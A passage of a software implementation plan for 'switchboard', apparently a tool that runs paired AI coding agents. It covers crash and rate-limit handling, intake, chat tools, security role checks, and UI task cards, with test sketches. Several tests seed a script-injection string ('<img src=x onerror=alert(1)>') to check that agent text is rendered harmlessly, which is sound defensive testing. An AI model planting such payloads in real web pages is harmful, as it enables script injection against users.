                                                                  # of this workflow within CRASH_WINDOW
  async def on_failed(channel, run: Run, error_kind: str, detail: str) -> bool
      # rate_limit (author): RunManager._auto_move(run, others[0]) ignoring settings.auto_move_on_limit;
      #   event "pair.account_moved" (Unread); resume text "continue where you left off"
      # rate_limit (reviewer) or no other account: state "Waiting for capacity until <reset>" (event
      #   "capacity.waiting", Unread); resumed by pump_queue at reset
      # crash/auth/other: first -> close session, resume (event "pair.crash_resumed", Unread);
      #   second within 30 min -> stop task, "task.stopped" (Interrupt)
  async def on_stall(channel, run: Run, verdict) -> bool    # first -> quiet restart ("stall.first");
                                                            # second -> "stall.second" interrupt (engine's ask)
  async def recover(kind) -> None    # re-attach both sessions (RunManager.recover already resumes runs),
      # redeliver undelivered messages once (seeded=True events), restore awaiting; never notifies
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_author_moves_account_on_429_quietly(w, a):
      w.fail_run(author, "rate_limit", "429 Too Many Requests"); w.settle()
      assert run_row(w, author)["account"] == "claude-b" and events(w, "pair.account_moved") and w.telegram_texts() == []
      assert w.resumed_prompts(author)[-1].startswith("continue where you left off")
  def test_codex_out_waits_quietly_then_resumes(w, a):
      cool_down(w, "codex-a", until=T0 + timedelta(hours=1)); start_round(w, a)
      assert w.pair_page(t)["agents"][1]["state"] == "Waiting for capacity until 11:00 UTC" and w.telegram_texts() == []
      w.tick(minutes=61); assert reviewer_started(w)
  def test_crash_auto_resumes_then_second_within_30min_stops(w, a):
      crash(w, author); assert resumed(w, author) and w.telegram_texts() == []
      w.tick(minutes=10); crash(w, author); assert w.task(t)["status"] == "cancelled" and w.telegram_texts()[-1].startswith("Stopped:")
  def test_crash_31_min_later_resumes_again(w, a): ...
  def test_first_stall_quiet_second_interrupts(w, a): ...
  def test_restart_reattaches_both_and_sends_nothing(w, a):
      mid_round(w, a); w.restart(); assert reattached(w, author) and reattached(w, reviewer) and w.telegram_texts() == []
  def test_restart_between_record_and_delivery_delivers_once(w, a):       # RF 3
      crash_after_record_before_send(w, a); w.restart(); assert delivered_count(w, msg_id) == 1
  ```
- [ ] **Step 2: Run them to see them fail.** Expected: a failure question raised, and no move.
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/e2e/test_p1_auto_move.py tests/e2e/test_m4r_recovery.py tests/test_retry_other_account.py`.
- [ ] **Step 5: Commit** `feat(switchboard): Pair limits, waits, crashes, stalls and restart (Pair Task 11)`.

### Task 12: Starting Pair tasks: New task API, intake sources, Improve (noise fix 2)

Wave W5: needs Tasks 9 (which owns `workflow/pair/admit.py`) and 10 (the gate and `pr.ready`). Task 12 adds only the sources.

**Files:**
- Modify:
  - `switchboard/src/switchboard/web/api.py` (`POST /tasks`)
  - `switchboard/src/switchboard/web/models.py`
  - `switchboard/src/switchboard/linear/intake.py:760`
  - `switchboard/src/switchboard/github_issues/intake.py:759`
  - `switchboard/src/switchboard/improve/proposals.py:138`
  - `switchboard/src/switchboard/improve/miner.py`
  - `switchboard/src/switchboard/improve/store.py`
  - `switchboard/src/switchboard/workflow/engine.py` (`_on_delivered` for `pair` on "PR ready")
  - `HOW-IT-WORKS.md` (§3a)
- Test:
  - `switchboard/tests/e2e/test_pair_sources.py` and `switchboard/tests/e2e/test_improve_merge.py`
  - artifacts `pair_sources.e2e.json` and `improve_merge.e2e.json`

**Interfaces:**
- **Consumes:** `admit_pair` and `start_pair` from `workflow/pair/admit.py` (Task 9); call them, do not rewrite them.
- **Produces:**
  ```python
  def intake_workflow(config: Config) -> Literal["pair", "deliver"]          # pair when enabled and default_for_intake
  # web: TaskCreate.workflow: Literal["pair", "deliver"] = "pair"; TaskCreate.max_rounds: int | None (1..20)
  # miner: Pattern.pattern_key -> "readonly_run" for type readonly_run, else type + shape;
  #   fingerprint = sha1(pattern_key); store.upsert_finding_tx merges evidence session ids into a 'new' finding
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_new_task_api_defaults_to_pair(w): r = w.api("POST", "/api/tasks", {"title": "X", "repo": "app", "body": "b", "start": True}); assert wf(w, r)["kind"] == "pair" and wf(w, r)["branch"] == f"sb/{r['id']}-x"
  def test_deliver_is_one_field_away(w): ... {"workflow": "deliver"} -> kind "deliver"
  def test_linear_and_github_issue_intake_start_pair(w): ...; and with default_for_intake false -> "deliver"
  def test_improve_finding_starts_as_pair_and_interrupts_only_at_gate_and_pr(w, a):
      start_finding(w); run_pair_to_pr(w, a); assert [i["kind"] for i in w.interrupts()] == ["pair.plan_ready", "pr.ready"]
  def test_pair_refused_when_disabled(w): w.edit_settings(pair={"enabled": False}); assert w.api("POST", "/api/tasks", {...}, status=409)
  def test_ten_readonly_sessions_make_one_finding(w):                        # fix 2
      mine(w, sessions=10, pattern="readonly_run"); f = findings(w); assert len(f) == 1 and len(f[0]["evidence"]["sessions"]) == 10
      mine(w, sessions=2, pattern="readonly_run"); assert len(findings(w)) == 1
  def test_linear_writeback_on_pr_ready(w): ...
  ```
- [ ] **Step 2: Run them to see them fail.**
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/e2e/test_m4l_intake.py tests/e2e/test_p2b_intake.py tests/e2e/test_p5a_miner.py tests/e2e/test_p5a_proposals.py`. The P5a and intake artifacts change on purpose (the workflow kind); list them.
- [ ] **Step 5: Commit** `feat(switchboard): Pair from New task, intake and Improve; Miner merges by pattern (Pair Task 12)`.

### Task 13: Chat tools for Pair

Wave W5: needs Tasks 9 (`admit_pair`, `PairChannel.post_operator`) and 10 (the gate that `approve_plan` answers).

**Files:**
- Modify:
  - `HOW-IT-WORKS.md` (§3a)
  - `switchboard/src/switchboard/orchestrator/tools.py`
  - `switchboard/src/switchboard/orchestrator/policy.py`
  - `switchboard/src/switchboard/orchestrator/prompt.py`
  - `switchboard/src/switchboard/security/rule_of_two.py` (orchestrator labels `peer_message_untrusted` and `linear_issue_untrusted`)
  - `switchboard/src/switchboard/security/probe.py` (non-user wake probe rows)
  - `switchboard/tests/test_m4s_wake.py` (pins)
- Test:
  - `switchboard/tests/e2e/test_pair_chat.py`
  - artifact `pair_chat.e2e.json`
  - regenerated `m4s_tools.e2e.json` and `m4s_rule_of_two.e2e.json`

**Interfaces:**
- **Produces** (tool, args, class):

  | Tool | Args | Class |
  |---|---|---|
  | `create_pair_task` | `repo`, `brief`, `max_rounds=None` | `USER_WAKE_TOOLS` (otherwise an unqueued draft, like `create_delivery`) |
  | `approve_plan` | `task` | `USER_WAKE_TOOLS`; answers the pending `pair_plan` gate with `approve` |
  | `comment_on_plan` | `task`, `text` | `USER_WAKE_TOOLS` |
  | `answer_escalation` | `task`, `text` | `USER_WAKE_TOOLS` |
  | `linear_read` | `ref` | `UNGATED_TOOLS` ("read-only: Core reads one Linear issue; fenced; writes nothing"); not in `NON_USER_SESSION_TOOLS` |
  | `pair_conversation` | `task`, `last=20` | `UNGATED_TOOLS` ("read-only: the stored peer conversation, fenced peer_message_untrusted"); not in `NON_USER_SESSION_TOOLS` |

  `send_to_run` on a Pair run (`USER_WAKE_TOOLS`, unchanged) is routed to `PairChannel.post_operator(task, text, to=<run's role>)`.

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_every_tool_classified_once(): assert set(TOOL_NAMES) == USER_WAKE_TOOLS | set(UNGATED_TOOLS) and not (USER_WAKE_TOOLS & set(UNGATED_TOOLS))
  def test_create_pair_task_from_chat_starts_it(w): w.chat("Pair on app: add login"); assert wf(w)["kind"] == "pair" and wf(w)["status"] == "active"
  def test_non_user_wake_cannot_approve_or_answer(w):
      for tool in ("approve_plan", "comment_on_plan", "answer_escalation"): assert "needs the operator's message" in w.brain.call_in_wake("run_idle", tool, {...})
  def test_chat_explains_the_dispute_from_the_conversation(w): out = w.brain.call("pair_conversation", {"task": t}); assert "<<<DATA peer_message_untrusted" in out
  def test_orchestrator_still_passes_rule_of_two(w): assert role_verdict(w, "orchestrator")["violates"] is False
  ```
- [ ] **Step 2: Run them to see them fail.**
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Run the six pin tests named in #74 (`test_orchestrator_*`, `test_claude_brain.py`) and `tests/e2e/test_m4s_rule_of_two.py` with `SWITCHBOARD_UPDATE_ARTIFACTS=1` once. Read the diff: only the new tool rows.
- [ ] **Step 5: Commit** `feat(switchboard): chat tools for Pair tasks (Pair Task 13)`.

### Task 14: Deliver's dispute loop and crash retry (noise fixes 1 and 3)

Wave W3: needs Task 2 only. Its tests read `attention_items` rows directly (`decision='interrupt'`, `closed_at IS NULL`), not `w.interrupts()` (a Task 9 helper), and do not assert `sent_at` (Task 3 writes it). The stuck text is asserted on `render.stuck_text(...)`, not on a Telegram send.

**Files:**
- Create:
  - `switchboard/src/switchboard/workflow/blockers.py`
- Modify:
  - `switchboard/src/switchboard/workflow/core_steps.py` (`return_to_builder_tx` around `:270`)
  - `switchboard/src/switchboard/workflow/agent_steps.py` (blockers at `:1106`)
  - `switchboard/src/switchboard/workflow/questions.py`
  - `switchboard/src/switchboard/core/runs.py` (`question()` for `decision` on a step run; `recover()` at `:970`; `failed()` at `:2126`)
  - `switchboard/src/switchboard/channels/render.py` (stuck text)
  - `HOW-IT-WORKS.md` (§5b)
- Test:
  - `switchboard/tests/e2e/test_deliver_noise.py`
  - artifact `deliver_noise.e2e.json`

**Interfaces:**
- **Produces:**
  ```python
  def normalise(text: str) -> str           # casefold, collapse whitespace, strip digits-only tokens and SHAs
  def blocker_key(packet_ref: str | None, text: str) -> str    # sha256(f"{packet_ref or ''}\n{normalise(text)}")[:16]
  @dataclass(frozen=True) class Seen: key: str; first_cycle: int; repeat: bool
  def record_tx(core: Core, wf_id: str, cycle: int, items: list[tuple[str | None, str]]) -> list[Seen]
  STUCK_TEXT = "Stuck on the same issue after {n} rounds: {sentence}"
  # questions.py: error_kind "stuck_repeat", actions ["publish_draft", "manual", "cancel"] (no one_more_cycle)
  # core_steps: when ANY packet of a correction repeats a key from an earlier cycle -> close the build loop with
  #   one "stuck_repeat" failure question (event "deliver.stuck_repeat"; spec §6.4 fix 1: the first occurrence
  #   interrupts, a repeat stops the delivery); the cap question offers one_more_cycle only when the new
  #   packets differ (rule unchanged)
  # runs.question(kind="decision") on a step run whose key repeats an earlier cycle -> deny the
  #   AskUserQuestion with STUCK_TEXT and raise the same stuck item; same cycle -> attention key = blocker key (no 2nd push)
  # runs.recover(): a `starting` run with no session_id is restarted (StepLaunch / start_task), not failed
  # runs.failed(error_kind="crash"): the crash is counted once per (task, step), not per run id, so a restart
  #   (a new run) still reaches "second". First crash -> if the run has a session_id: close and resume; if
  #   session_id is None: restart (StepLaunch / start_task, as recover() does), never resume; event "crash.first".
  #   Failing again for the same (task, step) -> the failure question as today (event "crash.second" / "task.stopped").
  #   Task 18 calls runs.failed(run, "crash", "never_started") from the heartbeat.
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  def test_same_packet_in_two_cycles_stops_with_one_item(w, a):
      review_corrections(w, a, packets=[P5]); review_corrections(w, a, packets=[P5])
      rows = attention_rows(w, decision="interrupt", open=True)        # reads attention_items directly
      assert [r["event_kind"] for r in rows] == ["deliver.stuck_repeat"]
      assert w.question()["body"]["error_kind"] == "stuck_repeat"
      assert render.stuck_text(w.question()).startswith("Stuck on the same issue after 2 rounds: ")
  def test_one_repeated_packet_among_new_ones_stops(w, a):     # F4: any repeat, not every packet
      review_corrections(w, a, packets=[P5]); review_corrections(w, a, packets=[P5, P6])
      assert w.question()["body"]["error_kind"] == "stuck_repeat"
  def test_different_packets_keep_cycling(w, a): ...
  def test_one_more_cycle_offered_only_when_packets_differ(w, a): ...
  def test_decision_then_blockers_same_packet_is_one_push(w, a): ...
  def test_restart_before_session_restarts_the_run(w): w.restart_during_start(); assert run(w)["status"] == "running" and w.questions() == []
  def test_transient_crash_auto_retries_once(w):
      w.fail_run(r, "crash", "ClosedResourceError()"); assert run(w)["status"] == "running" and w.questions() == []
      w.fail_run(current_run(w), "crash", "ClosedResourceError()"); assert w.question()["kind"] == "failure"   # second crash of the same (task, step), on the restarted run
  def test_crash_without_a_session_restarts_instead_of_resuming(w):   # F5
      r = run_without_session(w); w.fail_run(r, "crash", "never_started"); assert restarted(w, r) and not resumed(w, r)
  ```
- [ ] **Step 2: Run them to see them fail.**
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/e2e/test_m4_corrections.py tests/e2e/test_m4_cap.py tests/e2e/test_m4r_recovery.py tests/test_recovery.py`. The `m4_cap` artifact changes on purpose (the action list); list it.
- [ ] **Step 5: Commit** `fix(switchboard): stop on a repeated blocker; restart and retry crashed runs once (Pair Task 14)`.

### Task 15: doctor and the Rule of Two for Pair

**Files:**
- Modify:
  - `switchboard/src/switchboard/doctor.py`
  - `switchboard/src/switchboard/security/rule_of_two.py`
  - `switchboard/src/switchboard/security/probe.py`
  - `switchboard/tests/test_rule_of_two.py` (pins)
  - `HOW-IT-WORKS.md` (§3a)
- Test:
  - `switchboard/tests/e2e/test_pair_doctor.py`
  - artifact `pair_doctor.e2e.json`
  - regenerated `m4s_rule_of_two.e2e.json`

**Interfaces:**
- **Produces:**
  ```python
  # rule_of_two
  ROLES = (*ROLES, "pair_author", "pair_reviewer")
  ROLE_INPUTS["pair_author"] = ("brief", "brief_untrusted", "peer_message_untrusted", "operator_note",
                                "web", "github_text_untrusted", "linear_issue_untrusted", "repo")
  ROLE_INPUTS["pair_reviewer"] = ("brief", "peer_message_untrusted", "repo", "diff")
  PAIR_ACCEPTED_ROLES = frozenset({"pair_author"})   # laptop + pair_enabled only
  # probe.RoleVerdict.accepted: str | None; Assessment.violations() skips accepted verdicts
  # doctor
  def pair_checks(config: Config, runner: Runner) -> list[Check]     # only when pair_enabled
      # "pair branch protection <alias>": gh api repos/<slug>/branches/<default>/protection -> 200 PASS;
      #   else gh api repos/<slug>/rules/branches/<default> lists "pull_request" -> PASS;
      #   404 on both -> FAIL "unprotected: a Pair author could push to <default>; fix: protect it";
      #   any other error -> FAIL "unreadable: <reason>; fix: …"
      # "pair push rights <alias>": gh api repos/<slug> --jq .permissions.push == true
      # "pair reviewer": a configured codex account (_has_codex) and the codex binary
  # pair_reviewer: its write leg is recorded as "throwaway checkout only" (workspaceWrite on its own detached
  #   checkout, no network, never the author's worktree; R2). It still passes on its own.
  # _rule_of_two line, laptop + pair_enabled: "; pair_author: holds all three legs, an operator-accepted
  #   risk on this laptop (pair.enabled; a server refuses Pair)"
  ```

- [ ] **Step 1: Write the failing tests.**
  ```python
  @pytest.mark.parametrize("gh,want", [("protected", True), ("ruleset", True), ("unprotected", False), ("unreadable", False)])
  def test_branch_protection(w, gh, want): assert check(w, "pair branch protection app").ok is want
  def test_push_rights_and_codex(w): ...
  def test_accepted_risk_is_scoped_to_pair_author_on_a_laptop(w):           # RF 5
      assert "pair_author: holds all three legs, an operator-accepted risk" in rule_of_two_line(w)
      for mutate in (give_builder("WebFetch"), reviewer_network(True)):
          assert rule_of_two_check(w, mutate).ok is False
      out = run_cli(["doctor"], config=server_config(pair={"enabled": True}))      # F21: Pair on a server is refused at config load
      assert out.exit_code != 0 and "pair.enabled: true is refused in server mode" in out.stderr
  def test_pair_reviewer_passes_on_its_own(w):
      assert verdict(w, "pair_reviewer").violates() is False
      assert "throwaway checkout only" in verdict(w, "pair_reviewer").write_leg
  ```
- [ ] **Step 2: Run them to see them fail.**
- [ ] **Step 3: Implement.**
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/test_doctor.py tests/test_rule_of_two.py tests/e2e/test_m4s_rule_of_two.py`.
- [ ] **Step 5: Commit** `feat(switchboard): doctor and Rule of Two for Pair (Pair Task 15)`.

### Task 16: UI: the shared task card, New task's Pair / Deliver switch, and the Pair task page

Wave W5: needs Task 9 (`PairOut`, `pair_api`), Task 10 (the gate, which `pair_server.py` seeds), Task 5 (`POST /api/tasks/{id}/ack`, the Interrupt items) and the `TaskCreate.workflow` / `max_rounds` fields of Task 12 (merge 12 first, then `pnpm gen:api`). Every later Look task (17, 21 to 25) builds on the card and the browser world made here (L1, L11).

**Files:**
- Create:
  - `switchboard/src/switchboard/web/cards.py` (`CardOut`, `card_for`, `cards_for`, `GET /api/tasks/{task_id}/card`)
  - `switchboard/web-ui/src/components/TaskCard.tsx` (`TaskCard`, `StateDot`, `UnreadDot`)
  - `switchboard/web-ui/src/lib/cards.ts`
  - `switchboard/web-ui/src/pages/PairTaskPage.tsx`
  - `switchboard/web-ui/src/components/PairStages.tsx`
  - `switchboard/web-ui/src/components/PairConversation.tsx`
  - `switchboard/tests/e2e/pair_server.py` (the one Look browser world, L11)
  - `switchboard/web-ui/playwright.pair.config.ts`
  - `switchboard/web-ui/e2e/look.ts` (shared `checkPage`, `seed`, `shoot`)
  - `switchboard/web-ui/e2e/pair.spec.ts`
- Modify:
  - `switchboard/src/switchboard/web/models.py` (`TaskOut.workflow`, L15; fence `# Pair Task 16`)
  - `switchboard/src/switchboard/web/task_stage.py` (`task_out` fills `workflow`)
  - `switchboard/src/switchboard/web/api.py` (mount `cards_router`, fenced)
  - `switchboard/web-ui/src/pages/NewTask.tsx`
  - `switchboard/web-ui/src/components/NewTaskSheet.tsx`
  - `switchboard/web-ui/src/pages/TaskDetail.tsx` (the card header; `PairTaskPage` when `task.workflow === "pair"`)
  - `switchboard/web-ui/src/App.tsx` (fenced; the route stays `/tasks/:taskId`)
  - `switchboard/web-ui/src/api/queries.ts` (fenced)
  - `switchboard/web-ui/src/api/schema.d.ts` (`pnpm gen:api`)
  - `switchboard/web-ui/src/styles.css` (card, dot and tint rules on the 2e tokens; fenced)
  - `switchboard/web-ui/package.json` (`e2e:pair`)
  - `HOW-IT-WORKS.md` (§3a, and §11 "The dashboard")
- Test:
  - `switchboard/tests/e2e/test_look_cards.py`, artifact `look_cards.e2e.json`
  - `switchboard/web-ui/src/components/TaskCard.test.tsx`
  - `switchboard/web-ui/src/pages/PairTaskPage.test.tsx`
  - `switchboard/web-ui/src/pages/NewTask.test.tsx` (additions)
  - `switchboard/web-ui/e2e/pair.spec.ts`, screenshots `e2e/screens/look-t16-*.png`

**Interfaces:**
- **Consumes:**
  - `GET /api/pair/{task_id}`, `POST /api/pair/{task_id}/messages` (Task 9);
  - `POST /api/questions/{id}/answer`, `POST /api/tasks` with `workflow` and `max_rounds` (Task 12);
  - `POST /api/tasks/{id}/ack` and the Interrupt items (Task 5);
  - `attention_store.unread_tasks` (Task 2), `pair.records.get_state` (Task 1);
  - `core.latest_run_activity(run_id)`, `steps.clean`, `home_api.helper_children`, `task_stage.task_out`.
- **Produces, `web/cards.py`:**
  ```python
  CardState = Literal["needs_you", "working", "done", "idle"]
  Dot = Literal["attention", "working", "success", "danger", "neutral"]   # the Tone names of web-ui/src/lib/status.ts
  PREVIEW_LINES = 2
  DONE_KEEP = timedelta(hours=24)
  STOP_KINDS = frozenset({"task.stopped", "crash.second", "stall.second"})   # Needs you with a red dot
  class CardActionOut(BaseModel):
      label: str
      action: Literal["approve", "answer", "open", "open_pr", "start", "open_task", "snooze", "clear", "stop"]
      href: str | None = None; question_id: str | None = None; item_key: str | None = None
  class CardPairOut(BaseModel): phase: Literal["plan", "code"]; round: int; round_cap: int
  class CardChildOut(BaseModel): task_id: str; role: str; dot: Dot; preview: str; age_seconds: int
  class CardOut(BaseModel):
      task_id: str; title: str; state: CardState; dot: Dot
      preview: str; preview_kind: Literal["question", "message", "none"]
      repo: str; branch: str | None; age_seconds: int
      primary: CardActionOut; menu: list[CardActionOut]
      pair: CardPairOut | None; children: list[CardChildOut]; unread: bool
      settled_at: str | None                       # when it became done (the board's Done window)
  def preview_text(text: str | None) -> str        # the first PREVIEW_LINES non-empty lines, each steps.clean,
                                                   # joined by "\n"; "" for None. Plain text: tags and controls removed
  def state_of(*, status: str, open_interrupt: bool, live_run: bool, stage_reason: str | None) -> CardState
  def card_for(core: Core, config: Config, task_id: str, now: datetime) -> CardOut
  def cards_for(core: Core, config: Config, task_ids: Iterable[str], now: datetime) -> list[CardOut]
      # one read pass for many cards; a task whose parent is in task_ids is folded into the parent's
      # children (a Pair reviewer child, R1; a helper child, home_api.helper_children) and not returned
  # cards_router(core, config): GET /api/tasks/{task_id}/card -> CardOut (404 unknown task)
  ```
  `state_of`, first match wins:
  1. an open Interrupt attention item for the task (`decision='interrupt' AND closed_at IS NULL`): `needs_you` (dot `danger` when the item's kind is in `STOP_KINDS`, else `attention`);
  2. a run `starting` or `running`, or the stage reason is not in `home_api.NEEDS | SETTLED | READY` while the task is `active`: `working` (dot `working`);
  3. status `done`, or the stage reason in `READY | {"merged"}`: `done` (dot `success`);
  4. otherwise: `idle` (dot `neutral`).

  The preview is the pending question's summary (`preview_kind="question"`) when one is open, else the newest `run.message` of the task's newest run (`latest_run_activity`, `"message"`), else `""` (`"none"`). The age runs from the newest of the task's run `last_activity_at`, its open item's `created_at` and the task's `created_at`.

  The primary action:
  - Needs you on an approval question (`pair.plan_ready`, `deliver.plan_approval`, `plan_mode.ready`, `gate.*`): **Approve**;
  - Needs you on any other question: **Answer** (`/questions/{id}`);
  - `pr.ready`: **Open PR** (the PR URL);
  - an idle draft: **Start**;
  - otherwise: **Open** (`/tasks/{id}`).

  The menu (`⋯`) holds Open task, then Snooze 1 hour and Clear for a Needs-you item (the existing `/api/inbox/items/{key}/snooze|clear`), then Stop for a working task.
- **Produces, web UI:**
  - `<TaskCard card={CardOut} variant={"board" | "header"} selected? onOpen? />`:
    - `data-tint="attention"` on `needs_you`, `data-tint="success"` on `done`, no tint otherwise (`--attention-surface`/`--attention-edge`, `--success-surface`/`--success-edge`);
    - the preview is a text node in `<p className="card-preview">` clamped to 2 lines by CSS, never Markdown or HTML;
    - the meta line is `cardMeta(card)`;
    - exactly one `.button-primary`; the rest is a `RowMenu` labelled `More actions for <title>`;
    - a Pair card shows `pairLine(card.pair)`;
    - children sit behind a disclosure `<n> agents`;
    - `<UnreadDot />` while `card.unread`.
  - `<StateDot dot label />` (`role="img"`, `aria-label` = the state word: "Needs you", "Working", "Done", "Idle", "Stopped").
  - `lib/cards.ts`: `cardMeta(card: CardOut, now?: Date): string` (`"app · sb/t_x-add-login · 4m"`; the branch is left out when null) and `pairLine(pair: CardPairOut): string` (`"Planning · round 2"`, `"Coding · round 1"`).
  - `queries.ts` (fenced): `keys.card = (id: string) => ["task", id, "card"] as const` (under the `keys.task` prefix, so run events refresh it); `useTaskCard(taskId: string)`.
  - `<PairStages stage={"planning" | "plan_approval" | "coding" | "pr" | "merged"} />`.
  - `<PairConversation messages round onPost(text, to) />`, with role badges (Author, Reviewer, You, Core), verdict chips and agent text rendered as plain text, never as Markdown or HTML.
  - `PairTaskPage`, rendered by `TaskDetail` at `/tasks/:taskId` when `task.workflow === "pair"`. Below the card header it shows the stage strip, the conversation, one live line per agent (last message and age), quiet event lines, the gate (Plan PR link, Approve, Comment), Open PR and Stop. It calls `ack` on mount. The Deliver and manual task pages get the same card header and keep the rest.
  - New task: a segmented switch with Pair first, the repo picker and an optional "Max rounds" (1 to 20).
- **`pair_server.py`** (pattern: `p2c_server.py` on `p2e_server.make_app`):
  - `POST /_test/pair_world` -> `{phone|desktop: {planning, gate, coding}}` seeds one Pair task per browser project at each of those stages, with hostile peer text and a hostile last agent message (`<img src=x onerror=alert(1)>`, `**bold**`, a 3-line message);
  - later tasks add their own seed routes, each fenced `# Pair Task <n>`.
- **`playwright.pair.config.ts`:** phone (390x844, touch) and desktop (1280x800), UTC, en-US, `serviceWorkers: "block"`; `testMatch: ["pair.spec.ts", "look-*.spec.ts"]`; web server `uv run python -m tests.e2e.pair_server --port ${PORT}`. Screenshots go to `e2e/screens/look-*.png` (committed, never compared).
- **`e2e/look.ts`:** `checkPage(page, name)` (no sideways scroll, no serious or critical axe violation; the p2c helper moved here), `seed(request, route)` (one seed per server, cached in `test-results/`), `shoot(page, name, scheme, who)` -> `e2e/screens/look-<name>-<scheme>-<who>.png`.

- [ ] **Step 1: Write the failing tests.** `test_look_cards.py`'s docstring lists the failure modes first: a card in the wrong column for its state; an agent's markup or a third line in the preview; a pending question hidden behind the last message; a Pair card with no phase or round; a reviewer child shown as its own card; the unread dot surviving a view.
  ```python
  # tests/e2e/test_look_cards.py (PairWorld, Task 9)
  def test_card_state_follows_the_task(w, a):
      t = w.admit_pair("Add login", "Add a login page."); assert card(w, t)["state"] == "working"
      reach_gate(w, a, t); c = card(w, t)
      assert c["state"] == "needs_you" and c["dot"] == "attention" and c["primary"]["label"] == "Approve"
      w.tap("Approve"); code_to_pr(w, a, t); assert card(w, t)["primary"]["action"] == "open_pr"
      w.merge(pr_of(w, t)); w.tick(seconds=60); assert card(w, t)["state"] == "done" and card(w, t)["dot"] == "success"
      w.write_artifact("look_cards")
  def test_preview_is_two_clean_lines_of_the_last_message(w, a):
      a.say("author", "<img src=x onerror=alert(1)> one\n\n**two**\nthree")
      assert card(w, t)["preview"] == "one\n**two**" and card(w, t)["preview_kind"] == "message"
  def test_pending_question_preview_wins(w, a):
      escalate(w, a, t); c = card(w, t); assert c["preview_kind"] == "question" and c["primary"]["label"] == "Answer"
  def test_pair_card_shows_phase_and_round(w, a):
      two_rounds(w, a, t); assert card(w, t)["pair"] == {"phase": "plan", "round": 2, "round_cap": 5}
  def test_reviewer_child_folds_under_its_parent(w, a):
      start_round(w, a, t)
      assert [c["task_id"] for c in cards_for_ids(w, [t, reviewer_task(w, t)])] == [t]
      assert card(w, t)["children"][0]["role"] == "Reviewer"
  def test_unread_until_the_task_is_opened(w, a):
      peer_round(w, a, t); assert card(w, t)["unread"] is True
      w.api("POST", f"/api/tasks/{t}/ack"); assert card(w, t)["unread"] is False
  def test_stopped_task_is_needs_you_with_a_red_dot(w, a): ...   # third done failure -> dot "danger"
  ```
  ```ts
  // TaskCard.test.tsx
  it("tints only Needs you and Done", ...)        // data-tint for needs_you/done; none for working/idle
  it("renders a hostile preview as text", ...)     // "<img onerror>" shown literally; no <img>, no <strong>
  it("has one primary button and the rest in ⋯", ...)
  it("shows phase and round on a Pair card", ...)  // "Planning · round 2"
  it("folds children behind '2 agents'", ...)
  // PairTaskPage.test.tsx and NewTask.test.tsx
  it("defaults New task to Pair and sends workflow and max_rounds", ...)   // body {workflow:"pair", max_rounds:3}
  it("renders peer text as text", ...)                                      // "<img onerror>" shown literally
  it("shows Approve and Plan PR only at the gate", ...)
  it("puts the shared card at the top of every task page", ...)             // pair, deliver and manual
  ```
  ```ts
  // e2e/pair.spec.ts. Ways it can fail, written first: 1. agent text rendered as HTML or Markdown;
  // 2. Approve shown before the gate or missing at it; 3. the stage strip not moving after Approve;
  // 4. the card header missing or tinted on a working task; 5. sideways scroll or axe failure,
  // light or dark, phone or desktop.
  test("the gate task: Approve moves the strip to Coding; a message reaches both", async ({ page, request }, info) => {
    const ids = (await seed(request, "/_test/pair_world"))[info.project.name]!;
    for (const scheme of ["dark", "light"] as const) {
      await page.emulateMedia({ colorScheme: scheme });
      await page.goto(`/app/tasks/${ids.gate}`);
      await expect(page.getByRole("article", { name: /Add login/ })).toHaveAttribute("data-tint", "attention");
      await expect(page.getByText("<img src=x onerror=alert(1)>", { exact: false })).toBeVisible();
      await checkPage(page, `gate-${scheme}`); await shoot(page, "t16-pair-gate", scheme, info.project.name);
    }
    await page.getByRole("button", { name: "Approve" }).click();
    await expect(page.getByRole("listitem", { name: "Coding", current: "step" })).toBeVisible();
    // post "prefer JWT" to both; it shows in the thread as You
  });
  ```
- [ ] **Step 2: Run them to see them fail.** Run `uv run pytest -q tests/e2e/test_look_cards.py`, then `pnpm test -- TaskCard PairTaskPage NewTask` and `pnpm e2e:pair`. Expected: `ModuleNotFoundError: switchboard.web.cards`, 404 on `/api/tasks/{id}/card`, and missing components.
- [ ] **Step 3: Implement** `cards.py` (one read pass in `cards_for`), the components, the page and the browser world.
- [ ] **Step 4: Run them to pass.** Also run `uv run pytest -q tests/e2e/test_p2e_home.py tests/e2e/test_p2e_stage.py` (`TaskOut` gained a field), `pnpm build`, `pnpm test`, `pnpm e2e:p2c` and `pnpm e2e:p2e`.
- [ ] **Step 5: Commit** `feat(web-ui): the shared task card, Pair switch on New task and the Pair task page (Pair Task 16)`.

### Task 17: UI: Home as a board, and focus

Wave W6: needs Tasks 16 (the card, `cards_for`, the browser world), 5 (the Interrupt items and `ack`) and 3 (the stream `hello` frame and `POST /api/focus`). `home_api.py` stays Task 5's (F18): the board is a new read (L1).

**Files:**
- Create:
  - `switchboard/src/switchboard/web/board_api.py`
  - `switchboard/web-ui/src/components/Board.tsx`
  - `switchboard/web-ui/src/lib/focus.ts`
  - `switchboard/web-ui/e2e/look-home.spec.ts`
- Modify:
  - `switchboard/src/switchboard/web/api.py` (mount `board_router`, fenced)
  - `switchboard/web-ui/src/components/AppShell.tsx` (mounts `useFocusReporting`; fenced)
  - `switchboard/web-ui/src/pages/Home.tsx` (the board replaces Needs you / Moving / Ready)
  - `switchboard/web-ui/src/live/LiveEvents.tsx` (`keysFor` adds `keys.board`; fenced)
  - `switchboard/web-ui/src/api/queries.ts` (fenced)
  - `switchboard/web-ui/src/styles.css` (fenced)
  - `switchboard/tests/e2e/pair_server.py` (`/_test/board_world`, fenced)
  - `HOW-IT-WORKS.md` (§11 "The dashboard", and §5b for focus)
- Test:
  - `switchboard/tests/e2e/test_look_board.py`, artifact `look_board.e2e.json`
  - `switchboard/web-ui/src/pages/Home.test.tsx` and `HomeInbox.test.tsx` (rewritten for the board; each removed case is named in the report)
  - `switchboard/web-ui/e2e/look-home.spec.ts`, screenshots `e2e/screens/look-t17-*.png`

**Interfaces:**
